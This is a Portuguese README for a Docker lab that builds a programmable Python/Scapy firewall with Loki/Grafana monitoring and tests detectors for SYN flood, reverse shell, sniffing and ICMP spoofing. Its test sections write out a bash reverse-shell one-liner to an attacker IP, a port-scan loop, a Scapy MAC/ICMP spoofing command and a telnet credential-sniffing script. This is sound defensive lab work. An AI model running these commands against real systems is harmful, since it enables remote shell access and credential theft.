# TP4 - Firewall programável e monitorização de ataques

Laboratório em containers Docker: atacante, cliente legítimo, firewall (Python + Scapy + NFQUEUE),
servidor protegido (nginx + telnet) e monitorização (Loki + Grafana).
Topologia completa em [`topologia.md`](topologia.md); versão curta em [`topologia_simplificada.md`](topologia_simplificada.md).

> **Estado (7 dez):** lab completo; firewall com a política base (deny por defeito) e os detetores de SYN Flooding Attack, Reverse Shell, Sniffing e Sniff-and-then-Spoof.
> Os outros ataques estão em curso (ver `pontodasituacao.md`).

## Estrutura

```
.
├── docker-compose.yml     # todos os containers e redes do lab
├── .env                   # COMPOSE_PROJECT_NAME=tp4 (ficheiro escondido: confirmar com ls -a)
├── monitorizacao/
│   ├── enviador/          # enviador.py (ficheiro de eventos da firewall -> Loki)
│   ├── probe/             # probe.py (estado do nginx, telnet, Loki e Grafana)
│   ├── loki/              # Dockerfile + loki-config.yml
│   └── grafana/           # Dockerfile + provisioning/ (fonte de dados Loki e dashboard tp4-firewall.json)
├── scripts/
│   ├── pos_arranque.sh    # corre no host depois de cada "up" (sudo)
│   ├── medir.sh           # corre o gerador no cliente N vezes e junta os resultados
│   └── test_topologia.sh  # testa containers, rotas, conectividade e isolamento (sudo)
├── atacante/              # atacante (Scapy, tcpdump, nc, traceroute)
│   ├── Dockerfile
│   └── ataques/           # scripts de ataque (montado em /opt/ataques)
├── cliente/               # cliente legítimo (curl, telnet)
│   ├── Dockerfile
│   └── gerador/           # trafego_legitimo.py: HTTP + logins telnet, mede M1/M2 (montado em /opt/gerador)
├── resultados/            # medições do gerador (baseline, com e sem defesa)
├── servidor/              # nginx :80 + telnet :23 (imagem SEED)
│   ├── Dockerfile
│   └── html/index.html
└── firewall/              # firewall (Python + Scapy + NFQUEUE)
    ├── Dockerfile
    ├── start.sh           # interfaces, rota default, regras iptables; depois lança o Python
    └── src/               # código Python (montado como volume, não precisa de rebuild)
        ├── firewall.py    # loop principal: caminho de cada pacote e ciclo de 5 em 5 s
        ├── config.py      # parâmetros (lidos do ambiente) e constantes
        ├── eventos.py     # escrita dos eventos JSON, resumo e bloqueios agregados
        ├── ligacoes.py    # seguimento de ligações (tabela em memória)
        ├── acoes.py       # rate limit, temp block e reject
        ├── politica.py    # política base (deny por defeito)
        └── detetores/     # um ficheiro por ataque (passos 12 a 17)
```

## Requisitos

- VM SEED Ubuntu 20.04 com Docker e **docker-compose 1.27.x** (o comando é `docker-compose`, com hífen).
  Confirmar com `docker-compose --version`.
- Internet **só durante o build** (para descarregar a imagem SEED e instalar nginx, NetfilterQueue e Scapy).
  Em funcionamento, o lab não tem saída para fora (redes `internal`).

## Antes de começar: desligar os labs das aulas

Os labs SEED do TP1, TP2 e TP3 usam as mesmas subnets (10.9.0.0/24 e 192.168.60.0/24).
Se ainda existirem, o compose falha com `Pool overlaps with other one on this address space`.

```bash
docker network ls                          # procurar net-10.9.0.0 e net-192.168.60.0
cd <pasta do lab antigo> && docker-compose down
# ou, se já não houver containers a usá-las:
docker network rm net-10.9.0.0 net-192.168.60.0
```

## Arrancar o lab

Todos os comandos correm na **raiz do repositório** (onde está o `docker-compose.yml`).

```bash
docker-compose up -d --build               # constrói as imagens e arranca todos os containers
docker-compose ps                          # estado dos containers
```

Depois de **cada** `docker-compose up` (ou `docker restart` de um container), correr o script pós-arranque.
Faz, a partir do host, o que os containers não conseguem fazer sozinhos (por exemplo, `rp_filter=0` nas interfaces da firewall):

```bash
sudo ./scripts/pos_arranque.sh
```

### O que o script pós-arranque faz (e porquê)

| # | Onde | O quê | Porquê |
|---|---|---|---|
| 1 | host (iptables da VM) | `iptables -I DOCKER-USER -i br-ext -o br-ext -j ACCEPT` e o mesmo para a `br-int` | Nas redes `internal`, o Docker põe no iptables do **host** regras (chain `DOCKER-ISOLATION-STAGE-1`) que descartam pacotes com origem/destino fora da subnet da bridge. Como a firewall é um container a fazer de router, o pacote `10.9.0.5 -> 192.168.60.5` era descartado na br-ext antes de chegar à firewall. A chain `DOCKER-USER` é avaliada antes das regras do Docker; só aceitamos o que entra e sai pela **mesma** bridge (nada passa de uma bridge para outra através do host, e continua sem NAT). |
| 2 | firewall | `rp_filter=0` em `eth-ext`, `eth-int`, `eth-mon`, `lo` | As interfaces herdam `rp_filter=2` do host; o kernel descartaria pacotes antes da NFQUEUE. O uRPF é feito e registado pelo nosso código. |
| 3 | servidor | `default via 192.168.60.11` | A rede interna é `internal` (sem rota default do Docker); sem isto o servidor não responde ao cliente. |
| 4 | cliente, atacante | `192.168.60.0/24 via 10.9.0.11` | Para chegar ao servidor, passam sempre pela firewall. |
| 4b | probe | `192.168.60.0/24 via 172.20.0.11` | O probe testa o nginx e o telnet através da firewall (exceção só para o 172.20.0.7). |
| 5 | host | `ip link set dev br-ext type bridge ageing_time 0` | Modo hub: o atacante vê o tráfego do cliente (sniffing, RST, hijacking). |

Como confirmar o ponto 1 (se o `curl` do cliente ficar pendurado e a firewall não mostrar pacotes):

```bash
sudo iptables -L DOCKER-ISOLATION-STAGE-1 -v -n    # contadores (pkts) das linhas DROP da br-ext a subir = é este problema
sudo iptables -L DOCKER-USER -v -n                 # depois do script: devem aparecer as 2 regras ACCEPT (br-ext e br-int)
```

As regras da `DOCKER-USER` desaparecem quando a VM ou o serviço Docker reiniciam; o script volta a pô-las
(e não as duplica se já existirem).

Para confirmar que está tudo operacional e ligado como na topologia:

```bash
sudo ./scripts/test_topologia.sh           # ✔/✘ por teste; no fim, "N passaram, M falharam"
```

Para arrancar só um container (útil durante o desenvolvimento):

```bash
docker-compose up -d --build servidor
docker-compose up -d --build firewall
```

Para desligar tudo (apaga containers e redes, mantém as imagens):

```bash
docker-compose down
```

## Verificar o servidor

```bash
docker exec servidor ss -ltn               # deve mostrar 0.0.0.0:80 (nginx) e 0.0.0.0:23 (telnet) em LISTEN
```

## Verificar a firewall

```bash
docker logs firewall                       # saída do start.sh: interfaces renomeadas, rotas, regras iptables
docker logs -f firewall                    # o mesmo, a acompanhar em tempo real (Ctrl+C para sair)
docker exec firewall ip -br addr           # deve mostrar eth-ext 10.9.0.11, eth-int 192.168.60.11, eth-mon 172.20.0.11
docker exec firewall ip route              # deve ter "default via 10.9.0.1 dev eth-ext"
docker exec firewall iptables -S           # regras do FORWARD (política DROP + NFQUEUE)
docker exec firewall sysctl -a 2>/dev/null | grep -E "rp_filter|ip_forward"
                                           # ip_forward = 1; rp_filter = 0 (all, default e cada interface)
```

## Testar o caminho cliente -> firewall -> servidor

Num terminal, acompanhar a firewall:

```bash
docker logs -f firewall                    # cada pacote aparece como "origem -> destino proto ttl mac"
```

Noutro terminal:

```bash
docker exec cliente ip route               # deve ter "192.168.60.0/24 via 10.9.0.11"
docker exec cliente curl -s http://192.168.60.5      # deve devolver a página "TP4 - Servidor protegido"
docker exec -it cliente telnet 192.168.60.5          # login: seed / password: dees (sair com "exit")
```

## Verificar o atacante e o modo hub

```bash
cat /sys/class/net/br-ext/bridge/ageing_time        # deve ser 0 (modo hub)
docker exec -it atacante tcpdump -ni eth0 tcp port 23
# noutro terminal: docker exec -it cliente telnet 192.168.60.5
# o atacante deve ver os pacotes do telnet do cliente (10.9.0.5 <-> 192.168.60.5)
```

## Verificar o Loki e o Grafana

```bash
curl http://172.20.0.5:3100/ready          # no host (VM): deve responder "ready" (pode demorar ~15 s após arrancar)

# enviar um evento de teste diretamente para o Loki
curl -s -H "Content-Type: application/json" -X POST http://172.20.0.5:3100/loki/api/v1/push \
  --data "{\"streams\":[{\"stream\":{\"job\":\"teste\"},\"values\":[[\"$(date +%s%N)\",\"ola loki\"]]}]}"
```

Abrir `http://127.0.0.1:3000` no browser da VM (login `admin` / password do `.env`),
ir a **Explore**, escolher a fonte **Loki** e correr a query `{job="teste"}`: deve aparecer "ola loki".

## Verificar os eventos (firewall -> enviador -> Loki -> Grafana) e o probe

```bash
docker exec firewall tail -n 3 /var/log/firewall/eventos.jsonl   # eventos JSON escritos pela firewall
docker logs enviador | tail -5                                   # "enviados N eventos"
docker logs -f probe                                             # nginx=up telnet=up loki=up grafana=up
```

No Grafana (Explore, fonte Loki, modo Code):

| Query | Mostra |
|---|---|
| `{job="firewall"}` | todos os eventos da firewall |
| `{job="firewall", decision="allow"}` | resumos do tráfego permitido (um de 5 em 5 s) |
| `sum by (decision) (sum_over_time({job="firewall", event_type="decision"} \| json pacotes="counters.pacotes" \| unwrap pacotes \| __error__="" [1m]))` | pacotes por decisão no último minuto (`counters.pacotes` = quantos pacotes cada evento representa) |
| `{job="firewall", decision=~"drop\|reject\|rate_limit\|temp_block"}` | um evento por cada pacote bloqueado |
| `{job="firewall", event_type=~"detection\|action"}` | deteções e ações |
| `{job="firewall"} \| json \| traffic_src="10.9.0.105"` | filtra por um campo do JSON (só eventos com traffic) |
| `{job="probe", service="nginx"}` | estado do nginx ao longo do tempo |

O tráfego permitido **não** gera um evento por pacote, só o resumo periódico (`RESUMO_INTERVALO`, 5 s por omissão).
Para depurar, `LOG_PERMITIDOS=1` no ambiente da firewall volta a registar cada pacote permitido (não usar com ataques de débito).

**Atenção:** o enviador usa a rede da firewall. Se a firewall for reiniciada, reiniciar também o enviador
(e voltar a correr o script pós-arranque): `docker restart firewall enviador && sudo ./scripts/pos_arranque.sh`.

### Alterar o código da firewall

O código em `firewall/src/` é montado no container (não está dentro da imagem). Depois de o editar:

```bash
docker restart firewall enviador
sudo ./scripts/pos_arranque.sh
```

Só é preciso `docker-compose up -d --build firewall` se mudar o `Dockerfile` ou o `start.sh`.

## Dashboard no Grafana (passo 9)

O dashboard **TP4 Firewall** é carregado sozinho a partir de
`monitorizacao/grafana/provisioning/dashboards/tp4-firewall.json` e é a página inicial do Grafana.
Como o provisioning é copiado para dentro da imagem, depois de mudar estes ficheiros é preciso reconstruir:

```bash
docker-compose up -d --build grafana
docker restart probe                     # o probe passou a enviar também "up": 1/0
```

| Painel | O que mostra |
|---|---|
| Estado dos serviços | UP/DOWN do nginx, telnet, Loki e Grafana (DOWN se o probe falhou nos últimos 30 s) |
| Pacotes por decisão no período | totais de allow, drop, reject, rate_limit e temp_block no intervalo escolhido |
| Pacotes permitidos e bloqueados | a mesma coisa ao longo do tempo (janelas de 30 s) |
| Top 10 IPs bloqueados | quem foi mais bloqueado no período |
| Latência dos serviços | tempo de resposta do nginx e do telnet medido pelo probe |
| Ligações TCP novas aceites | SYNs que passaram (referência para o SYN flood) |
| Deteções e ações | início/fim de bloqueios temporários e, depois, as deteções |
| Últimos pacotes bloqueados | um por linha: decisão, origem -> destino, motivo |

Para ver o dashboard a mexer: correr os comandos de "Testar a política base" e abrir `http://127.0.0.1:3000`.
Mudanças feitas na interface ficam até o container ser recriado; para as guardar, **Export > Export as JSON**
e substituir o `tp4-firewall.json`.

## Medir a baseline (passo 11)

O gerador (`cliente/gerador/trafego_legitimo.py`) corre no cliente e usa o serviço como um utilizador normal,
através da firewall: um pedido HTTP por segundo e um login telnet completo (`seed`/`dees`) a cada 30 s.

- **M1**: % de pedidos HTTP com resposta 200 e a página TP4.
- **M2**: tempo de resposta HTTP (média, mediana e p95).
- **Telnet**: % de logins com sucesso, tempo da ligação TCP e do login completo, **à parte**:
  o login tem um atraso de ~10 s do lado do servidor, que não pode entrar no M2.

Na primeira vez (o cliente passa a montar o gerador e a pasta `resultados/`):

```bash
docker-compose up -d cliente
sudo ./scripts/pos_arranque.sh          # o cliente foi recriado e perdeu a rota
```

Medir a baseline (3 repetições de 5 minutos, sem ataques a correr, ~15 min):

```bash
./scripts/medir.sh baseline
```

No fim aparece o resumo das 3 repetições juntas, e fica em `resultados/baseline_resumo.json`.
O mesmo script serve para os testes de cada ataque, por exemplo `./scripts/medir.sh syn_sem_defesa 3 120`
enquanto o ataque corre noutro terminal. Comparar sempre com a baseline (Stopped / Reduced / Detected only / Not detected).

## Testar a política base (passo 10)

Depois de `docker restart firewall enviador && sudo ./scripts/pos_arranque.sh`:

```bash
# permitido: HTTP, telnet e ping do cliente para o servidor
docker exec cliente curl -s --max-time 5 http://192.168.60.5/           # página TP4
docker exec cliente ping -c 3 192.168.60.5                              # 3 respostas

# deny por defeito: porta fora da lista -> drop (fica pendurado até ao timeout)
docker exec cliente timeout 3 bash -c "</dev/tcp/192.168.60.5/22"; echo "saída: $?"   # 124 = timeout

# temp block: um varrimento de portas a partir do atacante (> DENY_MAX negados em DENY_JANELA s)
docker exec atacante bash -c 'for p in $(seq 1 30); do timeout 0.2 bash -c "</dev/tcp/192.168.60.5/$p"; done'
docker exec atacante curl -s --max-time 3 http://192.168.60.5/ || echo "bloqueado (DENY_BLOCK_DUR s)"

# reject: ligação nova a partir do servidor (como uma reverse shell) -> recusada logo, sem esperar
docker exec servidor timeout 3 bash -c "</dev/tcp/10.9.0.105/9090"; echo "saída: $?"   # 1 = "Connection refused"

docker exec firewall tail -n 20 /var/log/firewall/eventos.jsonl
```

No Grafana: `{job="firewall", event_type="action"}` mostra o início e o fim do bloqueio temporário.
Os parâmetros (`LIG_NOVAS_TAXA`, `ICMP_TAXA`, `DENY_MAX`, `DENY_BLOCK_DUR`, `LOG_BLOQ_MAX`, ...) estão em `firewall/src/config.py`
e podem ser mudados no `environment:` da firewall no `docker-compose.yml`.

## Reverse Shell (detetor `detetores/reverse_shell.py`)

Simula o servidor já comprometido (o comando que o hijacking injetaria). Depois de
`docker restart firewall enviador && sudo ./scripts/pos_arranque.sh`:

```bash
# terminal 1: o atacante fica à escuta
docker exec -it atacante nc -lnvp 9090
# terminal 2: o "comando injetado", corrido no servidor
docker exec servidor bash -c '/bin/bash -i > /dev/tcp/10.9.0.105/9090 0<&1 2>&1'
#   esperado: "Connection refused" logo; o nc do atacante não recebe nada
docker exec servidor bash -c 'echo teste > /dev/udp/10.9.0.105/9090'
#   variante UDP: também bloqueada (o nc -lnuvp 9090 não recebe nada)

# o atacante fica em temp block durante RSHELL_BLOCK_DUR (120 s):
docker exec atacante curl -s --max-time 3 http://192.168.60.5/ || echo "bloqueado"
# o cliente legítimo não é afetado:
docker exec cliente curl -s --max-time 3 http://192.168.60.5/ >/dev/null && echo "cliente ok"
# o ping 1.2.3.4 do Sniff-and-then-Spoof sai (sem resposta, porque o 1.2.3.4 não existe):
docker exec servidor ping -c 2 1.2.3.4            # sem eventos "Reverse Shell"

docker exec firewall grep -a '"Reverse Shell"' /var/log/firewall/eventos.jsonl | tail -n 5
```

No Grafana: `{job="firewall", attack="Reverse Shell"}`. Esperado: um `detection` crítico por destino,
um `action` (temp block do destino) e os `decision` de reject.

Medição **sem defesa** (a política base também recusa ligações do servidor, por isso é preciso
abrir o caminho no iptables durante o teste, e tirar no fim):

```bash
docker exec firewall iptables -I FORWARD 1 -s 192.168.60.5 -d 10.9.0.105 -j ACCEPT
docker exec firewall iptables -I FORWARD 1 -s 10.9.0.105 -d 192.168.60.5 -j ACCEPT
# ... correr o ataque: o nc do atacante recebe a shell ...
docker exec firewall iptables -D FORWARD -s 192.168.60.5 -d 10.9.0.105 -j ACCEPT
docker exec firewall iptables -D FORWARD -s 10.9.0.105 -d 192.168.60.5 -j ACCEPT
```

## Sniffing (detetor `detetores/sniffing.py`)

O sniffer é passivo: a firewall não o vê. Deteta a **exposição** (password telnet em claro,
alerta médio, "Detected only") e trava o **uso** das credenciais roubadas: depois de um login,
o utilizador fica associado ao MAC que o fez durante `SNIFF_EXPOSTA_DUR` (3600 s);
um login com o mesmo utilizador a partir de outro MAC leva drop,
temp block do MAC durante `SNIFF_BLOCK_DUR` (300 s) e alerta alto ("Stopped").
A password nunca é escrita nos eventos (só o nome do utilizador).

Depois de `docker restart firewall enviador && sudo ./scripts/pos_arranque.sh`:

```bash
# terminal 1: o atacante faz sniffing (TP1 2.1C)
docker exec -it atacante python3 /opt/ataques/sniffing.py
# terminal 2: o cliente faz login (seed / dees) e sai com "exit"
docker exec -it cliente telnet 192.168.60.5
#   esperado no terminal 1: "10.9.0.5:... escreveu: seed" e "... escreveu: dees" (o sniffing resulta)
#   esperado na firewall: um "detection" médio (password em claro)
docker exec firewall grep -a '"Sniffing"' /var/log/firewall/eventos.jsonl | tail -n 3
docker exec firewall grep -ac dees /var/log/firewall/eventos.jsonl   # tem de dar 0

# terminal 2: o atacante usa a password roubada
docker exec -it atacante telnet 192.168.60.5
#   esperado: aparece "login:", escreve-se seed + Enter e a sessão fica pendurada (drop);
#   sair com Ctrl+] e "quit"
docker exec firewall grep -a '"Sniffing"' /var/log/firewall/eventos.jsonl | tail -n 3
#   esperado: "detection" alto (credenciais usadas a partir de outra origem, outcome Stopped)
#   e "action" (temp block do MAC do atacante durante 300 s)
docker exec atacante curl -s --max-time 3 http://192.168.60.5/ || echo "bloqueado"
docker exec cliente curl -s --max-time 3 http://192.168.60.5/ >/dev/null && echo "cliente ok"
docker exec -it cliente telnet 192.168.60.5    # o cliente continua a entrar
```

No Grafana: `{job="firewall", attack="Sniffing"}`. Com o gerador (`scripts/medir.sh`) a correr,
aparece um `detection` médio a cada login telnet (30 s): M1 = logins em claro com alerta.

Medição **sem defesa** (só deteta, o login do atacante entra): pôr `- SNIFF_REUSO_BLOQ=0` no
`environment:` da firewall no `docker-compose.yml`, `docker-compose up -d firewall` e
`sudo ./scripts/pos_arranque.sh`; repetir o login do atacante (entra na shell, e o evento alto sai com
outcome "Detected only"). No fim tirar a linha e voltar a fazer `up -d`.
Para tirar o bloqueio antes dos 300 s (ex.: entre testes de outros ataques): `docker restart firewall enviador && sudo ./scripts/pos_arranque.sh`.

## Sniff-and-then-Spoof (detetor `detetores/sniff_spoof.py`)

O servidor faz ping para fora (`1.2.3.4`, que não existe); o atacante vê o echo request no hub e
responde com um echo reply forjado (`atacante/ataques/sniff_spoof.py`). A firewall guarda cada
pedido (IP, id, seq) e verifica cada resposta que entra pela eth-ext para a rede interna:

| Linha | Indicador | Resposta |
|---|---|---|
| B | MAC de origem da resposta diferente do MAC do next hop (tabela ARP da firewall) | drop, alerta alto; temp block do MAC (`SNIFFSPOOF_BLOCK_DUR`, 120 s) só se houver pedido pendente e o MAC não for "provado" (handshake TCP completo na última hora) |
| A | sem pedido pendente com o mesmo IP/id/seq, ou depois de `ICMP_TIMEOUT` (10 s) | drop, alerta baixo |
| C | segunda resposta ao mesmo pedido (duplicado) | drop da segunda, alerta alto, "Detected only" |

O next hop `10.9.0.1` tem uma entrada ARP fixa com um MAC de ninguém (`NEXTHOP_MAC`, posta pelo
`start.sh`): o 10.9.0.1 real é a própria br-ext, e o hub não espalha tramas para o MAC dela.
Confirmar:

```bash
docker exec firewall ip neigh show 10.9.0.1     # lladdr 02:00:00:00:00:01 PERMANENT
```

Testes (terminal 1 = atacante, terminal 2 = servidor; parar o atacante sempre com **Ctrl-C**, nunca Ctrl-Z).
Depois de cada teste: `docker exec firewall grep -a '"Sniff-and-then-Spoof"' /var/log/firewall/eventos.jsonl | tail -n 5`.

```bash
# 0. sem ataque: o 1.2.3.4 não responde
docker exec servidor ping -c 10 1.2.3.4                                   # 0 received

# 1. ataque com o MAC verdadeiro do atacante (linha B)
docker exec -it atacante python3 /opt/ataques/sniff_spoof.py              # terminal 1
docker exec servidor ping -c 10 1.2.3.4                                   # terminal 2: 0 received
#   eventos: detection alto "MAC diferente do next hop", action (temp block do MAC), drops/temp_block
#   (se o atacante fez algum curl ao servidor na última hora, está "provado": só drops, sem temp block;
#    para ver o bloqueio, reiniciar antes a firewall, que limpa os provados)

# 2. ataque com o MAC do next hop forjado (limite da defesa)
docker exec -it atacante python3 /opt/ataques/sniff_spoof.py --mac-forjado
docker exec servidor ping -c 10 1.2.3.4                                   # 10 received, sem eventos

# 3. resposta atrasada, com o MAC forjado para passar a linha B (linha A)
docker exec -it atacante python3 /opt/ataques/sniff_spoof.py --mac-forjado --atraso 12
docker exec servidor ping -c 5 1.2.3.4                                    # 0 received
#   eventos: 5 detection baixo "sem pedido pendente" + drops; sem temp block
#   (o script responde a um pedido de cada vez: esperar ~1 min antes do Ctrl-C)

# 4. falsos positivos: ping a um host que existe, sem ataque
docker exec atacante pkill -f sniff_spoof.py                              # garantir que não há atacante
docker exec servidor ping -c 5 10.9.0.5                                   # 5 received, sem eventos

# 5. duplicado: ping ao cliente com o atacante a forjar o MAC do cliente (linha C)
docker exec -it atacante python3 /opt/ataques/sniff_spoof.py --mac-forjado
docker exec servidor ping -c 5 10.9.0.5                                   # 5 received, sem "(DUP!)"
#   eventos: 5 detection alto "echo reply duplicado" (Detected only) + drops

# 6. o atacante tenta pôr o cliente bloqueado: um reply forjado com o MAC do cliente, sem ping
MAC_CLI=$(docker exec cliente cat /sys/class/net/eth0/address)
MAC_FW=$(docker exec firewall cat /sys/class/net/eth-ext/address)
docker exec atacante python3 -c "from scapy.all import *; sendp(Ether(src='$MAC_CLI', dst='$MAC_FW')/IP(src='1.2.3.4', dst='192.168.60.5')/ICMP(type=0, id=1, seq=1), iface='eth0', verbose=0)"
docker exec cliente curl -s --max-time 3 http://192.168.60.5/ >/dev/null && echo "cliente ok"
#   eventos: detection alto com "mac_bloqueado": false + drop; nenhum temp block do MAC do cliente
```

Resultados no lab (7 dez):

| Teste | M1 (received) | Resultado |
|---|---|---|
| Sem defesa (antes do detetor) | 10/10 | o ataque funciona |
| 1. MAC verdadeiro | 0/10 | Stopped (linha B) |
| 2. MAC do next hop forjado | 10/10 | Not detected (limitação: `limitacoes_e_duvidas.md`) |
| 3. Atraso + MAC forjado | 0/5 | Stopped (linha A) |
| 4. Ping ao cliente sem ataque | 5/5 | 0 falsos positivos |
| 5. Ping ao cliente + MAC do cliente forjado | 5/5, sem DUP | Detected only (linha C) |
| 6. Reply forjado com o MAC do cliente (sem ping e durante um ping) | 0/5 | drop e alerta, `mac_bloqueado: false`: o cliente não é bloqueado |
| 1 (repetido depois da alteração) | 0/10 | o atacante (não provado) continua a levar temp block |

Medição **sem defesa** com o detetor ligado (só deteta): `- SNIFFSPOOF_DEFESA=0` no `environment:` da
firewall e recriar a firewall e o enviador (ver `ContainerConfig` em "Problemas conhecidos").
O temp block (teste 1) apanha todo o tráfego do MAC do atacante durante 120 s: antes de testar outro
ataque, esperar ou `docker restart firewall enviador && sudo ./scripts/pos_arranque.sh`.

O ping a `10.9.0.5` sai porque o cliente está na whitelist de saída (`SAIDA_PERMITIDA` em `config.py`);
sem isso, o detetor de Reverse Shell tratava-o como ataque e bloqueava o IP do cliente.

## Problemas conhecidos

| Sintoma | Causa | Solução |
|---|---|---|
| `unknown shorthand flag: 'd' in -d` | `docker compose` (v2) não existe na VM SEED | usar `docker-compose` (com hífen) |
| `Pool overlaps with other one on this address space` | redes de um lab antigo (TP1/TP2/TP3) | ver "Antes de começar" |
| Redes com nome `projeto_...` em vez de `tp4_...` | falta o ficheiro `.env` na raiz | copiar o `.env` (confirmar com `ls -a`) |
| `No chain/target/match by that name` no `docker logs firewall` | módulo NFQUEUE não carregado no kernel da VM | `sudo modprobe nfnetlink_queue xt_NFQUEUE` e `docker restart firewall` |
| Aviso `Some networks were defined but are not used` | só parte dos containers arrancou | normal; desaparece com o lab completo |
| `can't open file '/opt/firewall/firewall.py'` e a firewall não aparece no `docker ps` | falta `firewall/src/firewall.py` no repositório (o Docker monta uma pasta vazia) | copiar a pasta `firewall/src/` inteira (todos os `.py` e `detetores/`) e `docker start firewall` |
| `curl` do cliente fica pendurado e a firewall não mostra pacotes | o iptables do host (regras do Docker para redes `internal`) descarta o tráfego dentro da br-ext/br-int | correr `sudo ./scripts/pos_arranque.sh` (acrescenta as regras na chain DOCKER-USER) |
| `curl` devolve `403 Forbidden` (nginx) | o `index.html` veio da pasta partilhada sem permissão de leitura para o nginx | o Dockerfile já faz `chmod 644`; `docker-compose up -d --build servidor` e `sudo ./scripts/pos_arranque.sh` |
| `KeyError: 'ContainerConfig'` (ou `No such image`) ao fazer `docker-compose up` | bug do docker-compose 1.29 com o Docker recente, ao **recriar** um container | `docker rm -f <container>` (se for a firewall, também `enviador`), depois `docker-compose up -d <container>` e `sudo ./scripts/pos_arranque.sh` |
| `exec /bin/sh: exec format error` no build | imagem SEED de Intel/AMD numa máquina ARM | os Dockerfiles usam `ARG TARGETARCH` sem valor por omissão e `FROM base-${TARGETARCH:-amd64}`: confirmar que não voltou a ter `=amd64` |
| O atacante não vê o `ping 1.2.3.4` do servidor | a firewall está a usar o MAC real do 10.9.0.1 (a br-ext), e o hub não espalha tramas para a própria bridge | `docker exec firewall ip neigh show 10.9.0.1` tem de mostrar `02:00:00:00:00:01 PERMANENT`; senão `docker-compose up -d --build firewall` |
| Grafana mostra `failed to load its application files` | Firefox da VM SEED demasiado antigo para o Grafana 11 | `sudo apt update && sudo apt install --only-upgrade firefox`, fechar e reabrir o Firefox |
